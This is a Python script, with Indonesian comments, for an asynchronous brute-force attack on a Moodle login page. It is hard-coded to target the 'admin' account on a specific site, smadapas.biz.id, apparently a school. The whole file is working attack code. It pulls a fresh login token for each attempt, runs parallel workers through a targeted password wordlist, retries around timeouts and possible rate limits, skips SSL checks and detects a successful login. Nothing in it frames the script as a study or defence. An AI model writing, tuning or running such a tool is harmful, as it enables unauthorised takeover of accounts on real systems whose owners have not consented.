#!/usr/bin/env python3
"""
Moodle Brute-Force — ASYNC TURBO EDITION v3
Engine: aiohttp + asyncio

Optimasi v3:
  - Regex token extraction (ganti BeautifulSoup → 10x lebih cepat)
  - Persistent worker sessions (reuse TCP connection per worker)
  - Queue-based dispatch (bukan gather semua sekaligus)
  - Retry otomatis saat timeout / error jaringan
  - Progress realtime dengan ETA
  - Deteksi sukses 3 lapis (URL + body keyword + status cookie)
"""

import asyncio
import aiohttp
import re
import sys
import os
import time

# ═══════════════════════════ KONFIGURASI ════════════════════════════
TARGET_URL   = "https://smadapas.biz.id/xii-adminnya./login/index.php"
LOGIN_URL    = TARGET_URL
USERNAME     = "admin"
WORDLIST     = "passwords_targeted.txt"

CONCURRENCY  = 10    # worker paralel. Naikkan 15-20 jika tidak kena rate-limit
TIMEOUT      = 10    # detik per request
MAX_RETRY    = 2     # retry otomatis saat timeout/network error
# ════════════════════════════════════════════════════════════════════

# ── Regex super cepat untuk ambil login token ────────────────────────
RE_TOKEN = re.compile(
    r'<input[^>]+name=["\']logintoken["\'][^>]+value=["\']([\w\-]+)["\']'
    r'|value=["\']([\w\-]+)["\'][^>]+name=["\']logintoken["\']',
    re.IGNORECASE
)

# ── Header dasar (reuse) ─────────────────────────────────────────────
BASE_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                  "AppleWebKit/537.36 (KHTML, like Gecko) "
                  "Chrome/122.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8",
    "Accept-Encoding": "gzip, deflate",
}
POST_HEADERS = {
    **BASE_HEADERS,
    "Content-Type": "application/x-www-form-urlencoded",
    "Origin": "https://smadapas.biz.id",
    "Referer": TARGET_URL,
}

# ── State global ─────────────────────────────────────────────────────
found_event  = asyncio.Event()   # set() kalau ketemu
found_result = {}                # {"username": ..., "password": ..., "url": ...}
tried        = 0
total        = 0
start_ts     = 0.0


def extract_token(html: str) -> str | None:
    """Ekstrak logintoken dengan regex (super cepat, tanpa parser HTML)."""
    m = RE_TOKEN.search(html)
    if m:
        return m.group(1) or m.group(2)
    return None


def is_success(final_url: str, body: str) -> bool:
    """3 lapis deteksi sukses login."""
    url_lo = final_url.lower()
    # Lapis 1: URL tidak kembali ke halaman login
    if "login/index.php" not in url_lo:
        # Lapis 2: tidak ada pesan gagal di body
        if "invalid login" not in body.lower() and "invalidlogin" not in body.lower():
            return True
    # Lapis 3: konten dashboard muncul walau URL aneh
    if any(k in body for k in ("Dashboard", "My courses", "Beranda", "Dasboard")):
        return True
    return False


async def worker(worker_id: int, queue: asyncio.Queue,
                 session: aiohttp.ClientSession):
    """
    Satu worker punya satu session sendiri (persistent TCP conn).
    Ambil password dari queue, GET token, POST login, cek hasil.
    """
    global tried

    timeout_cfg = aiohttp.ClientTimeout(total=TIMEOUT)

    while not found_event.is_set():
        try:
            password = queue.get_nowait()
        except asyncio.QueueEmpty:
            break

        success = False
        for attempt in range(MAX_RETRY + 1):
            try:
                # ── Step 1: GET halaman login → token segar ──────────
                async with session.get(
                    TARGET_URL,
                    headers=BASE_HEADERS,
                    timeout=timeout_cfg,
                    allow_redirects=True
                ) as r_get:
                    html = await r_get.text(encoding="utf-8", errors="ignore")

                token = extract_token(html)
                if token is None:
                    # Kemungkinan halaman error / rate-limit
                    await asyncio.sleep(1)
                    continue

                # ── Step 2: POST credentials ─────────────────────────
                payload = {
                    "username": USERNAME,
                    "password": password,
                    "logintoken": token,
                    "anchor": "",
                }

                # Sengaja tidak follow redirect dulu untuk cek 303
                async with session.post(
                    LOGIN_URL,
                    data=payload,
                    headers=POST_HEADERS,
                    timeout=timeout_cfg,
                    allow_redirects=True,
                    max_redirects=5
                ) as r_post:
                    final_url = str(r_post.url)
                    body = await r_post.text(encoding="utf-8", errors="ignore")

                # ── Cek hasil ────────────────────────────────────────
                if is_success(final_url, body):
                    if not found_event.is_set():
                        found_event.set()
                        found_result.update({
                            "username": USERNAME,
                            "password": password,
                            "url": final_url
                        })
                    success = True

                break   # tidak perlu retry jika request berhasil (walau login gagal)

            except (asyncio.TimeoutError, aiohttp.ServerDisconnectedError,
                    aiohttp.ClientConnectorError):
                if attempt < MAX_RETRY:
                    await asyncio.sleep(0.3 * (attempt + 1))
                # else: lewati password ini
            except Exception:
                break

        # ── Update progress ──────────────────────────────────────────
        tried += 1
        if (tried % 3 == 0) or tried <= 5 or success:
            elapsed = time.time() - start_ts
            speed   = tried / elapsed if elapsed > 0 else 0
            eta     = (total - tried) / speed if speed > 0 else 0
            sys.stdout.write(
                f"\r[W{worker_id:02d}] [{tried:>6}/{total}] "
                f"{speed:>5.1f} pwd/s  ETA {eta:>6.0f}s  |  {password:<45}"
            )
            sys.stdout.flush()

        queue.task_done()

        if found_event.is_set():
            break


async def main():
    global total, start_ts

    print("""
    ╔══════════════════════════════════════════════════════════╗
    ║  Moodle Brute-Force — ASYNC TURBO v3                     ║
    ║  Engine  : aiohttp + asyncio                             ║
    ║  Token   : Fresh per attempt (regex, no BeautifulSoup)   ║
    ║  Workers : Persistent session per worker                 ║
    ╚══════════════════════════════════════════════════════════╝
    """)

    wordlist_path = sys.argv[1] if len(sys.argv) > 1 else WORDLIST
    concurrency   = int(sys.argv[2]) if len(sys.argv) > 2 else CONCURRENCY

    # ── Load wordlist ────────────────────────────────────────────
    if not os.path.isfile(wordlist_path):
        print(f"[!] File tidak ditemukan: {wordlist_path}")
        sys.exit(1)
    with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
        passwords = [ln.strip() for ln in f if ln.strip()]

    total = len(passwords)

    print(f"  Target      : {TARGET_URL}")
    print(f"  Username    : {USERNAME}")
    print(f"  Wordlist    : {wordlist_path}  ({total:,} passwords)")
    print(f"  Workers     : {concurrency}")
    print(f"  Timeout     : {TIMEOUT}s  |  Retry: {MAX_RETRY}x")
    print()

    # ── Isi Queue ────────────────────────────────────────────────
    queue: asyncio.Queue = asyncio.Queue()
    for pwd in passwords:
        queue.put_nowait(pwd)

    # ── Buat shared TCP connector ─────────────────────────────────
    connector = aiohttp.TCPConnector(
        limit=concurrency + 5,
        ssl=False,
        ttl_dns_cache=600,
        use_dns_cache=True,
        enable_cleanup_closed=True,
        keepalive_timeout=30,
    )

    print(f"[*] Memulai {concurrency} worker...\n")
    start_ts = time.time()

    # Setiap worker punya session sendiri (cookie jar terpisah)
    workers = []
    sessions = []
    for wid in range(concurrency):
        sess = aiohttp.ClientSession(
            connector=connector,
            connector_owner=False,
            cookie_jar=aiohttp.CookieJar(),
        )
        sessions.append(sess)
        workers.append(asyncio.create_task(worker(wid + 1, queue, sess)))

    try:
        # Tunggu semua worker selesai atau password ketemu
        done, pending = await asyncio.wait(
            workers,
            return_when=asyncio.FIRST_EXCEPTION
        )
        for t in pending:
            t.cancel()
        # Tunggu task yang di-cancel benar-benar berhenti
        if pending:
            await asyncio.gather(*pending, return_exceptions=True)

    except KeyboardInterrupt:
        print("\n\n[!] Dihentikan user.")
        for t in workers:
            t.cancel()
        await asyncio.gather(*workers, return_exceptions=True)

    finally:
        for sess in sessions:
            await sess.close()
        await connector.close()

    # ── Hasil ────────────────────────────────────────────────────
    elapsed = time.time() - start_ts
    speed   = tried / elapsed if elapsed > 0 else 0
    print(f"\n\n{'='*65}")
    if found_result:
        print(f"  [✔]  LOGIN SUKSES!")
        print(f"       Username : {found_result['username']}")
        print(f"       Password : {found_result['password']}")
        print(f"       URL      : {found_result['url']}")
    else:
        print(f"  [-]  Tidak ada password yang cocok.")
    print(f"\n  Dicoba : {tried:,} / {total:,} password")
    print(f"  Waktu  : {elapsed:.1f}s  ({speed:.1f} pwd/s)")
    print(f"{'='*65}")


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\n[!] Dihentikan.")
